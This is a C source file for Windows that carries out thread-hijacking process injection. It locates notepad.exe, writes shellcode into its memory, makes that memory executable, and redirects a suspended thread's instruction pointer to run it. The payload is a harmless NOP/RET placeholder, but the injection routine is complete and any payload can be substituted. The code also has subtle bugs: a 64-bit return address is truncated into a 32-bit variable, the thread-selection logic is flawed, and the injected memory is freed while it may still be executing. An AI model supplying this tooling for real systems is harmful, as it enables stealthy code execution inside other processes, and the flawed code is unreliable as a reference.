#include <stdio.h>
#include <windows.h>
#include <tlhelp32.h>

DWORD  GetPidByName(LPCWSTR wszProcessName) {

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to take snapshot!\nErro: %lu\n", GetLastError());
        return 0;
    }

    PROCESSENTRY32W pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if (!Process32FirstW(hSnap,&pe32)) {
        printf("[-] Failed to read process!\nError: %lu\n", GetLastError());
        CloseHandle(hSnap);
        return 0;
    }

    DWORD dwPid = 0;

    do {

        if (_wcsicmp(pe32.szExeFile, wszProcessName) == 0) {
            dwPid = pe32.th32ProcessID;
            break;
        }

    } while (Process32NextW(hSnap, &pe32));

    if (dwPid == 0) {
        printf("[!] Failed to find process; start the process first.\n");
        return 0;
    }

    printf("[+] Process Found!\nPID: %lu\n\n", dwPid);

    CloseHandle(hSnap);
    return dwPid;
}

DWORD GetThreadByName(DWORD dwPid, BOOL bSkipMain) {

    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to take snapshot of threads!\nError: %lu\n", GetLastError());
        return 0;
    }

    THREADENTRY32 te = { 0 };
    te.dwSize = sizeof(THREADENTRY32);
    
    if (!Thread32First(hSnap, &te)) {
        printf("[-] Failed to locate threds!\nError: %lu\n", GetLastError());
        return 0;
    }

    DWORD dwTid = 0;
    DWORD dwFirstTid = 0;

    do {

        if (te.th32OwnerProcessID != dwPid){
            continue;
        }

        if (dwFirstTid == 0) {
            dwFirstTid = te.th32ThreadID;
        }

        if (bSkipMain && dwFirstTid == 0 ) {
            continue;
        }

        dwTid = te.th32ThreadID;
        break;
    } while (Thread32Next(hSnap, &te));

    CloseHandle(hSnap);

    if (dwTid == 0) dwTid = dwFirstTid;
    if (!dwTid){
        printf("[-] Unable to track threads!\nError: %lu\n", GetLastError());
    }
    printf("[+] Tracked the thread at: %lu\n", dwTid);

    return dwTid;

}

BOOL HijackThread(DWORD dwPid, BYTE* pShellcode, SIZE_T sShellcode) {

    HANDLE hProcess = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE, FALSE, dwPid);

    if (!hProcess) {
        printf("[-] Failed to Open process.\nError: %lu\n", GetLastError());
        return FALSE;
    }

    LPVOID lpRemoteAddr = VirtualAllocEx(hProcess, NULL, sShellcode, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if  (lpRemoteAddr == 0) {
        printf("[-] Memory allocation failed inside process.\nError: %lu\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Memory allocation inside PID: %lu successful!\n",dwPid);

    SIZE_T sBytesWritten = 0;
    if (!WriteProcessMemory(hProcess, lpRemoteAddr, pShellcode, sShellcode, &sBytesWritten)) {
        printf("[-] Failed to write over memory: %p\nError: %lu",lpRemoteAddr, GetLastError() );
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Wrote %zu/%zu bytes in memory\n",sBytesWritten, sShellcode);

    DWORD dwOldProtect = 0;
    if (!VirtualProtectEx(hProcess, lpRemoteAddr, sShellcode, PAGE_EXECUTE_READ, &dwOldProtect)) {
        printf("[-] Permission flip RW -> RX Failed.\nError: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Permission flipped RW -> RX\n");

    DWORD dwTid = GetThreadByName(dwPid, TRUE);
    if (!dwTid) {
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    HANDLE hThread = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, dwTid);
    if (!hThread) {
        printf("[-] Failed to open thread!\nError: %lu\n", GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Thread oepened. Handle: %p\n", hThread);

    DWORD dwPrevCount = SuspendThread(hThread);

    if (dwPrevCount == (DWORD)-1) {
        printf("[-] Suspend Failed!\nError: %lu\n", GetLastError());
        CloseHandle(hThread);
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Thread suspended. Previous count -> %lu\n",dwPrevCount);

    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_FULL;

    if (!GetThreadContext(hThread, &ctx)) {
        printf("[-] Failed to get context of Thread.\nError: %lu\n",GetLastError());
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        CloseHandle(hThread);
        return FALSE;
    }

    printf("[+] Context Captured:\n");
    printf("    RIP: 0x%016llX (where thread was executing)\n", ctx.Rip);
    printf("    RSP: 0x%016llX (top of thread's stack)\n", ctx.Rsp);
    printf("    RAX: 0x%016llX (return value / syscall)\n", ctx.Rax);

    DWORD dwOldRip = ctx.Rip;
    
    ctx.Rsp &= ~0xF;
    printf("[!] Putting down RSP one plate; so first plate becomes empty.\n");
    ctx.Rsp -= 8;

    if (!WriteProcessMemory(hProcess, (LPVOID)ctx.Rsp, &dwOldRip, sizeof(DWORD64), NULL)) {
        printf("[-] Failed writing return address: %lu\n", GetLastError());
        ResumeThread(hThread);
        CloseHandle(hThread);
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Pushed old RIP: 0x%llX\n", dwOldRip);
    printf("[!] Top plate of stack is 0x%llX\n\n", dwOldRip);

    printf("[!] Setting up current RIP to our shell code.\n");
    ctx.Rip = (DWORD64)lpRemoteAddr;

    printf("[+] RIP redirected");

    if (!SetThreadContext(hThread, &ctx)) {
        printf("[-] SetThreadContext Failed: %lu\n", GetLastError());
        ResumeThread(hThread);
        CloseHandle(hThread);
        VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    printf("[+] Thread Context Modified.\n");

    ResumeThread(hThread);

    printf("[+] Thread resumed -> Executing shell code.\n");

    Sleep(2000);

    CloseHandle(hThread);
    VirtualFreeEx(hProcess, lpRemoteAddr, 0, MEM_RELEASE);
    CloseHandle(hProcess);
    printf("[+] Cleaned Up..\n");

    return TRUE;

}

int main(int argc, wchar_t* argv[]) {

    if (argc < 2) {
        wprintf(L"Usage: %s <process.exe>\n", argv[0]);
        wprintf(L"  e.g. %s notepad.exe\n",   argv[0]);
        return 1;
    }   
    
    BYTE pShellcode[] = {
        0x90, 0x90, 0x90, 0x90,
        0x90, 0x90, 0x90, 0x90,
        0xC3   // RET
    };

    DWORD dwPid = GetPidByName(L"notepad.exe");
    if (!dwPid) return 1;

    printf("\n");

    if(!HijackThread(dwPid, pShellcode, sizeof(pShellcode))) {
        printf("[-] Hijack operation failed.\nError: %lu",GetLastError());
    }
    printf("[+] Hijack successful\n");

    return 0;

}